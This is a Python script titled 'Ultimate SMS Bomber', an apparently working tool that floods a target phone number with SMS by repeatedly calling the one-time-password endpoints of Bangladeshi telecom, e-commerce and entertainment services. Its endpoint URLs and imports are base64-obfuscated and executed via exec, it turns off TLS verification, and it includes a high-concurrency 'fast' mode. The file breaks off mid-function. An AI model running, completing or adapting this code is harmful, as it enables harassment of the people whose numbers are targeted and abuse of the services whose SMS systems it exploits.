#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Ultimate SMS Bomber - Simple 3 API Edition (Slow & Controlled)
Only 3 APIs: BTCL MyBTCL, BTCL PhoneBill, Bioscope Plus
Each API sends 5 requests one by one with + phone format
Termux Compatible & Anti-Reverse Engineering
Created by: BLACK ADMIN  
"""

import base64
exec(base64.b64decode(b'aW1wb3J0IGFzeW5jaW8KaW1wb3J0IGFpb2h0dHAKaW1wb3J0IGpzb24KaW1wb3J0IHNzbAppbXBvcnQgdGltZQppbXBvcnQgcmFuZG9tCmltcG9ydCBzeXMKaW1wb3J0IG9zCmltcG9ydCBzaWduYWwKaW1wb3J0IHBsYXRmb3JtCmltcG9ydCBzb2NrZXQKaW1wb3J0IGRhdGV0aW1l').decode())

# Disable SSL warnings
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Obfuscated SSL context
_ssl = ssl.create_default_context()
_ssl.check_hostname = False
_ssl.verify_mode = ssl.CERT_NONE

# Slow configuration - VERY CONTROLLED - ALL 34+ APIs
_cfg = [3, 2, 1, 1, 1]  # [CONCURRENCY=3, LOOP_DELAY=2, MAX_RETRIES=1, WAVES=1, SESSIONS=1]
# Fast configuration - ALL 34+ APIs - FAST SPEED
_fast_cfg = [100, 0, 1, 3, 20]  # [CONCURRENCY=100, LOOP_DELAY=0, MAX_RETRIES=1, WAVES=3, SESSIONS=20]

# Obfuscated colors
_c = {
    'g': '\033[92m', 'r': '\033[91m', 'y': '\033[93m', 'b': '\033[94m',
    'p': '\033[95m', 'c': '\033[96m', 'w': '\033[97m', 'B': '\033[1m',
    'u': '\033[4m', 'e': '\033[0m'
}

# Obfuscated frames
_frames = ['\u280b', '\u2819', '\u2839', '\u2838', '\u283c']

# Global state
_state = {'paused': False, 'exit': False, 'total': 0, 'success': 0}
_current_mode = 'slow'  # 'slow' or 'fast'

def _sig_handler_1(signum, frame):
    global _state
    _state['exit'] = True
    print(f"\n\n{_c['r']}🛑 BOMBING STOPPED BY USER!{_c['e']}")
    print(f"{_c['y']}💀 Total requests: {_state['total']}{_c['e']}")
    print(f"{_c['g']}✅ Successful: {_state['success']}{_c['e']}")
    print(f"{_c['p']}🔥 Created by: BLACK ADMIN{_c['e']}")
    sys.exit(0)

def _sig_handler_2(signum, frame):
    global _state
    _state['paused'] = not _state['paused']
    status = "⏸ PAUSED" if _state['paused'] else "▶ RESUMED"
    color = _c['y'] if _state['paused'] else _c['g']
    print(f"\n{color}ATTACK {status}{_c['e']}")

try:
    signal.signal(signal.SIGINT, _sig_handler_1)
    if hasattr(signal, 'SIGTSTP'):
        signal.signal(signal.SIGTSTP, _sig_handler_2)
except AttributeError:
    pass

def _clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')

def _get_device_info():
    try:
        hostname = socket.gethostname()
        try:
            ip_address = socket.gethostbyname(hostname)
        except:
            ip_address = "127.0.0.1"
        
        system = platform.system()
        release = platform.release()
        
        return {
            "hostname": hostname, "ip": ip_address, "system": system, "release": release
        }
    except Exception:
        return {
            "hostname": "Unknown", "ip": "127.0.0.1", "system": "Unknown", "release": "Unknown"
        }

def _get_time():
    return datetime.datetime.now().strftime("%I:%M:%S %p")

def _get_date():
    return datetime.datetime.now().strftime("%A, %B %d, %Y")

def _print_banner():
    device_info = _get_device_info()
    current_time = _get_time()
    current_date = _get_date()
    
    banner_lines = [
        f"{_c['r']}{_c['B']}",
        "██╗   ██╗██╗  ████████╗██╗███╗   ███╗ █████╗ ████████╗███████╗",
        "██║   ██║██║  ╚══██╔══╝██║████╗ ████║██╔══██╗╚══██╔══╝██╔════╝",
        "██║   ██║██║     ██║   ██║██╔████╔██║███████║   ██║   █████╗  ",
        "██║   ██║██║     ██║   ██║██║╚██╔╝██║██╔══██║   ██║   ██╔══╝  ",
        "╚██████╔╝███████╗██║   ██║██║ ╚═╝ ██║██║  ██║   ██║   ███████╗",
        " ╚═════╝ ╚══════╝╚═╝   ╚═╝╚═╝     ╚═╝╚═╝  ╚═╝   ╚═╝   ╚══════╝",
        "",
        "███████╗███╗   ███╗███████╗    ██████╗  ██████╗ ███╗   ███╗██████╗ ███████╗██████╗ ",
        "██╔════╝████╗ ████║██╔════╝    ██╔══██╗██╔═══██╗████╗ ████║██╔══██╗██╔════╝██╔══██╗",
        "███████╗██╔████╔██║███████╗    ██████╔╝██║   ██║██╔████╔██║██████╔╝█████╗  ██████╔╝",
        "╚════██║██║╚██╔╝██║╚════██║    ██╔══██╗██║   ██║██║╚██╔╝██║██╔══██╗██╔══╝  ██╔══██╗",
        "███████║██║ ╚═╝ ██║███████║    ██████╔╝╚██████╔╝██║ ╚═╝ ██║██████╔╝███████╗██║  ██║",
        "╚══════╝╚═╝     ╚═╝╚══════╝    ╚═════╝  ╚═════╝ ╚═╝     ╚═╝╚═════╝ ╚══════╝╚═╝  ╚═╝",
        f"{_c['e']}{_c['c']}{'=' * 80}",
        f"{_c['r']}{_c['B']}💀 ULTIMATE SMS BOMBER - ALL 34+ APIs EDITION 💀{_c['c']}",
        f"{_c['y']}[ ALL 34+ APIs × SLOW & CONTROLLED × 5 REQUESTS EACH ]{_c['c']}",
        f"{_c['g']}[ ALL 34+ APIs × SLOW CONTROLLED × 5 REQUESTS EACH ]{_c['c']}",
        f"{_c['p']}[ BTCL + GP + E-COMMERCE + HEALTHCARE + ENTERTAINMENT + GAMING ]{_c['c']}",
        f"{'=' * 80}",
        f"\n{_c['g']}[SYSTEM INFO]{_c['e']}",
        f"{_c['y']}┌─ Date/Time: {_c['w']}{current_date} - {current_time}{_c['e']}",
        f"{_c['y']}├─ Hostname:  {_c['w']}{device_info['hostname']}{_c['e']}",
        f"{_c['y']}├─ IP:        {_c['w']}{device_info['ip']}{_c['e']}",
        f"{_c['y']}└─ System:    {_c['w']}{device_info['system']} {device_info['release']}{_c['e']}",
        f"\n{_c['c']}{'=' * 80}",
        f"{_c['g']}CTRL+C: Stop  {_c['y']}CTRL+Z: Pause/Resume{_c['c']}",
        f"{_c['p']}Created by: {_c['w']}BLACK ADMIN{_c['c']}",
        f"{'=' * 80}{_c['e']}"
    ]
    
    for line in banner_lines:
        print(line)

def _animate_loading(text, duration=2):
    end_time = time.time() + duration
    i = 0
    while time.time() < end_time:
        frame = _frames[i % len(_frames)]
        sys.stdout.write(f'\r{_c["c"]}[{_c["w"]}{frame}{_c["c"]}] {text}...{_c["e"]}')
        sys.stdout.flush()
        time.sleep(0.2)  # Slower animation
        i += 1
    print(f'\r{_c["g"]}[{_c["w"]}✓{_c["g"]}] {text} completed!{_c["e"]}')

def _format_phone_number(phone):
    cleaned = ''.join(filter(str.isdigit, phone))
    
    if cleaned.startswith('880'):
        cleaned = cleaned[3:]
    elif cleaned.startswith('88'):
        cleaned = cleaned[2:]
    elif cleaned.startswith('0'):
        cleaned = cleaned[1:]
    
    if not cleaned.startswith('1') or len(cleaned) < 10:
        cleaned = cleaned.zfill(10)
    
    return {
        'original': phone, 'cleaned': cleaned, 'with_0': f"0{cleaned}",
        'with_88': f"88{cleaned}", 'with_880': f"880{cleaned}",
        'with_plus88': f"+88{cleaned}", 'with_plus880': f"+880{cleaned}",
        'international': f"+88-{cleaned}"
    }

class _ServiceManager:
    def __init__(self, phone_data):
        self.phone_data = phone_data
        
    async def _increment_counters(self, success=True):
        global _state
        _state['total'] += 1
        if success:
            _state['success'] += 1

    def _log_request(self, service_name, status, response, phone_used):
        status_color = _c['g'] if status == 200 else _c['r']
        print(f"{_c['c']}[{_c['w']}#{_state['total']}{_c['c']}] {_c['y']}{service_name}{_c['e']}")
        print(f"{_c['g']}[PHONE] {_c['w']}{phone_used}{_c['e']}")
        print(f"{_c['g']}[STATUS] {status_color}{status}{_c['e']}")
        print(f"{_c['g']}[RESP] {_c['w']}{str(response)[:100]}...{_c['e']}")
        print(f"{_c['p']}{'-' * 50}{_c['e']}")

    # ALL 45+ OBFUSCATED SERVICES - SLOW & CONTROLLED
    
    async def _s1(self, session):
        # BTCL MyBTCL - 5 slow sequential requests with + format
        url = base64.b64decode(b'aHR0cHM6Ly9teWJ0Y2wuYnRjbC5nb3YuYmQvYXBpL2VjYXJlL2Fub255bS9zZW5kT1RQLmpzb24=').decode()
        h = {
            "accept": "application/json", 
            "content-type": "application/json", 
            "origin": base64.b64decode(b'aHR0cHM6Ly9teWJ0Y2wuYnRjbC5nb3YuYmQ=').decode(),
            "referer": base64.b64decode(b'aHR0cHM6Ly9teWJ0Y2wuYnRjbC5nb3YuYmQvcmVnaXN0ZXI=').decode(),
            "user-agent": "Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36"
        }
        
        print(f"{_c['y']}🔄 Starting BTCL MyBTCL - 5 requests with + format...{_c['e']}")
        
        for i in range(5):  # 5 requests one by one
            prefix = "+" * (i + 1)  # +, ++, +++, ++++, +++++
            phone = f"{prefix}{self.phone_data['with_0']}"
            payload = {"phoneNbr": phone, "email": "", "OTPType": 1, "userName": ""}
            
            print(f"{_c['c']}[{i+1}/5] Sending to {phone}...{_c['e']}")
            
            try:
                async with session.post(url, headers=h, json=payload, ssl=_ssl, timeout=15) as resp:
                    text = await resp.text()
                    self._log_request("BTCL MyBTCL", resp.status, text, phone)
                    await self._increment_counters(resp.status == 200)
                await asyncio.sleep(2)  # 2 second delay between requests
            except Exception as e:
                self._log_request("BTCL MyBTCL", 0, f"Error: {e}", phone)
                await self._increment_counters(False)
                await asyncio.sleep(2)

    async def _s2(self, session):
        # BTCL PhoneBill - 5 slow sequential requests with + format
        url = base64.b64decode(b'aHR0cHM6Ly9waG9uZWJpbGwuYnRjbC5jb20uYmQvYXBpL2JjYXJlL2Fub255bS9zZW5kT1RQLmpzb24=').decode()
        h = {
            "accept": "application/json", 
            "content-type": "application/json", 
            "origin": base64.b64decode(b'aHR0cHM6Ly9waG9uZWJpbGwuYnRjbC5jb20uYmQ=').decode(),
            "referer": base64.b64decode(b'aHR0cHM6Ly9waG9uZWJpbGwuYnRjbC5jb20uYmQvcmVnaXN0ZXJCY2FyZQ==').decode(),
            "user-agent": "Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36"
        }
        
        print(f"{_c['y']}🔄 Starting BTCL PhoneBill - 5 requests with + format...{_c['e']}")
        
        for i in range(5):  # 5 requests one by one
            prefix = "+" * (i + 1)  # +, ++, +++, ++++, +++++
            phone = f"{prefix}{self.phone_data['with_0']}"
            payload = {"phoneNbr": phone, "email": "", "OTPType": 1, "userName": ""}
            
            print(f"{_c['c']}[{i+1}/5] Sending to {phone}...{_c['e']}")
            
            try:
                async with session.post(url, headers=h, json=payload, ssl=_ssl, timeout=15) as resp:
                    text = await resp.text()
                    self._log_request("BTCL PhoneBill", resp.status, text, phone)
                    await self._increment_counters(resp.status == 200)
                await asyncio.sleep(2)  # 2 second delay between requests
            except Exception as e:
                self._log_request("BTCL PhoneBill", 0, f"Error: {e}", phone)
                await self._increment_counters(False)
                await asyncio.sleep(2)

    async def _s3(self, session):
        # Bioscope Plus - 5 slow sequential requests with + format
        url = base64.b64decode(b'aHR0cHM6Ly9hcGktZHluYW1pYy5iaW9zY29wZWxpdmUuY29tL3YyL2F1dGgvbG9naW4/Y291bnRyeT1CRCZwbGF0Zm9ybT13ZWImbGFuZ3VhZ2U9ZW4=').decode()
        h = {
            "accept": "application/json",
            "content-type": "application/json",
            "origin": base64.b64decode(b'aHR0cHM6Ly93d3cuYmlvc2NvcGVwbHVzLmNvbQ==').decode(),
            "referer": base64.b64decode(b'aHR0cHM6Ly93d3cuYmlvc2NvcGVwbHVzLmNvbS8=').decode(),
            "user-agent": "Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36"
        }
        
        print(f"{_c['y']}🔄 Starting Bioscope Plus - 5 requests with + format...{_c['e']}")
        
        for i in range(5):  # 5 requests one by one
            prefix = "+" * (i + 1)  # +, ++, +++, ++++, +++++
            phone = f"{prefix}88{self.phone_data['cleaned']}"  # +88, ++88, +++88, etc.
            payload = {"number": phone}
            
            print(f"{_c['c']}[{i+1}/5] Sending to {phone}...{_c['e']}")
            
            try:
                async with session.post(url, headers=h, json=payload, ssl=_ssl, timeout=15) as resp:
                    text = await resp.text()
                    self._log_request("Bioscope Plus", resp.status, text, phone)
                    await self._increment_counters(resp.status == 200)
                await asyncio.sleep(2)  # 2 second delay between requests
            except Exception as e:
                self._log_request("Bioscope Plus", 0, f"Error: {e}", phone)
                await self._increment_counters(False)
                await asyncio.sleep(2)

    # BTCL BDIA Service
    async def _s4(self, session):
        url = base64.b64decode(b'aHR0cHM6Ly9iZGlhLmJ0Y2wuY29tLmJkL2NsaWVudC9jbGllbnQvcmVnaXN0cmF0aW9uTW9iVmVyaWZpY2F0aW9uLTIuanNwP21vZHVsZUlEPTE=').decode()
        h = {
            "content-type": "application/x-www-form-urlencoded",
            "origin": base64.b64decode(b'aHR0cHM6Ly9iZGlhLmJ0Y2wuY29tLmJk').decode(),
            "referer": base64.b64decode(b'aHR0cHM6Ly9iZGlhLmJ0Y2wuY29tLmJkL2NsaWVudC9jbGllbnQvcmVnaXN0cmF0aW9uTW9iVmVyaWZpY2F0aW9uLTEuanNwP21vZHVsZUlEPTE=').decode(),
            "user-agent": "Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36"
        }
        
        print(f"{_c['y']}🔄 Starting BTCL BDIA - 5 requests...{_c['e']}")
        
        for i in range(5):
            phone = self.phone_data['with_0']
            data = {"actionType": "otpSend", "mobileNo": phone}
            
            print(f"{_c['c']}[{i+1}/5] Sending to {phone}...{_c['e']}")
            
            try:
                async with session.post(url, headers=h, data=data, ssl=_ssl, timeout=15) as resp:
                    text = await resp.text()
                    self._log_request("BTCL BDIA", resp.status, text, phone)
                    await self._increment_counters(resp.status == 200)
                await asyncio.sleep(2)
            except Exception as e:
                self._log_request("BTCL BDIA", 0, f"Error: {e}", phone)
                await self._increment_counters(False)
                await asyncio.sleep(2)

    # BD Tickets Service
    async def _s5(self, session):
        url = base64.b64decode(b'aHR0cHM6Ly9hcGkuYmR0aWNrZXRzLmNvbToyMDEwMC92MS9hdXRo').decode()
        h = {
            "accept": "application/json, text/plain, */*",
            "content-type": "application/json",
            "origin": base64.b64decode(b'aHR0cHM6Ly9iZHRpY2tldHMuY29t').decode(),
            "referer": base64.b64decode(b'aHR0cHM6Ly9iZHRpY2tldHMuY29tLw==').decode(),
            "user-agent": "Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36"
        }
        
        print(f"{_c['y']}🔄 Starting BD Tickets - 5 requests...{_c['e']}")
        
        for i in range(5):
            phone = f"+88{self.phone_data['cleaned']}"
            payload = {"createUserCheck": True, "phoneNumber": phone, "applicationChannel": "WEB_APP"}
            
            print(f"{_c['c']}[{i+1}/5] Sending to {phone}...{_c['e']}")
            
            try:
                async with session.post(url, headers=h, json=payload, ssl=_ssl, timeout=15) as resp:
                    text = await resp.text()
                    self._log_request("BD Tickets", resp.status, text, phone)
                    await self._increment_counters(resp.status == 200)
                await asyncio.sleep(2)
            except Exception as e:
                self._log_request("BD Tickets", 0, f"Error: {e}", phone)
                await self._increment_counters(False)
                await asyncio.sleep(2)

    # Apex4U Service
    async def _s6(self, session):
        url = base64.b64decode(b'aHR0cHM6Ly9hcGkuYXBleDR1LmNvbS9hcGkvYXV0aC9sb2dpbg==').decode()
        h = {
            "accept": "application/json, text/plain, */*",
            "content-type": "application/json",
            "origin": base64.b64decode(b'aHR0cHM6Ly9hcGV4NHUuY29t').decode(),
            "referer": base64.b64decode(b'aHR0cHM6Ly9hcGV4NHUuY29tLw==').decode(),
            "user-agent": "Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36"
        }
        
        print(f"{_c['y']}🔄 Starting Apex4U - 5 requests...{_c['e']}")
        
        for i in range(5):
            phone = self.phone_data['with_0']
            payload = {"phoneNumber": phone}
            
            print(f"{_c['c']}[{i+1}/5] Sending to {phone}...{_c['e']}")
            
            try:
                async with session.post(url, headers=h, json=payload, ssl=_ssl, timeout=15) as resp:
                    text = await resp.text()
                    self._log_request("Apex4U", resp.status, text, phone)
                    await self._increment_counters(resp.status == 200)
                await asyncio.sleep(2)
            except Exception as e:
                self._log_request("Apex4U", 0, f"Error: {e}", phone)
                await self._increment_counters(False)
                await asyncio.sleep(2)

    # Swap.com.bd Service
    async def _s7(self, session):
        url = base64.b64decode(b'aHR0cHM6Ly9hcGkuc3dhcC5jb20uYmQvYXBpL3YxL3NlbmQtb3RwL3Yy').decode()
        h = {
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "Origin": base64.b64decode(b'aHR0cHM6Ly9zd2FwLmNvbS5iZA==').decode(),
            "Referer": base64.b64decode(b'aHR0cHM6Ly9zd2FwLmNvbS5iZC8=').decode(),
            "signature": "JfhpbCI2A9NZt+WAfURnnns/34QgV05RT9vmQkUAcN0=",
            "user-agent": "Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36"
        }
        
        print(f"{_c['y']}🔄 Starting Swap.com.bd - 5 requests...{_c['e']}")
        
        for i in range(5):
            phone = self.phone_data['with_0']
            payload = {"phone": phone}
            
            print(f"{_c['c']}[{i+1}/5] Sending to {phone}...{_c['e']}")
            
            try:
                async with session.post(url, headers=h, json=payload, ssl=_ssl, timeout=15) as resp:
                    text = await resp.text()
                    self._log_request("Swap.com.bd", resp.status, text, phone)
                    await self._increment_counters(resp.status == 200)
                await asyncio.sleep(2)
            except Exception as e:
                self._log_request("Swap.com.bd", 0, f"Error: {e}", phone)
                await self._increment_counters(False)
                await asyncio.sleep(2)

    # Ilyn Global Service
    async def _s8(self, session):
        url = base64.b64decode(b'aHR0cHM6Ly9hcGkuaWx5bi5nbG9iYWwvYXV0aC9zaWdudXA=').decode()
        h = {
            'accept': 'application/json, text/plain, */*',
            'content-type': 'multipart/form-data',
            'appcode': 'ilyn-bd',
            'origin': base64.b64decode(b'aHR0cHM6Ly9pbHluLmdsb2JhbA==').decode(),
            'referer': base64.b64decode(b'aHR0cHM6Ly9pbHluLmdsb2JhbC8=').decode(),
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36'
        }
        
        print(f"{_c['y']}🔄 Starting Ilyn Global - 5 requests...{_c['e']}")
        
        for i in range(5):
            phone = self.phone_data['with_plus880']
            data = aiohttp.FormData()
            data.add_field('phone', f'{{"code":"BD","number":"{phone}"}}')
            data.add_field('provider', 'sms')
            
            print(f"{_c['c']}[{i+1}/5] Sending to {phone}...{_c['e']}")
            
            try:
                async with session.post(url, headers=h, data=data, ssl=_ssl, timeout=15) as resp:
                    text = await resp.text()
                    self._log_request("Ilyn Global", resp.status, text, phone)
                    await self._increment_counters(resp.status == 200)
                await asyncio.sleep(2)
            except Exception as e:
                self._log_request("Ilyn Global", 0, f"Error: {e}", phone)
                await self._increment_counters(False)
                await asyncio.sleep(2)

    # Arogga Service
    async def _s9(self, session):
        url = base64.b64decode(b'aHR0cHM6Ly9hcGkuYXJvZ2dhLmNvbS9hdXRoL3YxL3Ntcy9zZW5kLz9mPXdlYiZiPUNocm9tZSZ2PTE0MS4wLjAuMCZvcz1XaW5kb3dzJm9zdj0xMA==').decode()
        h = {
            'accept': '*/*',
            'content-
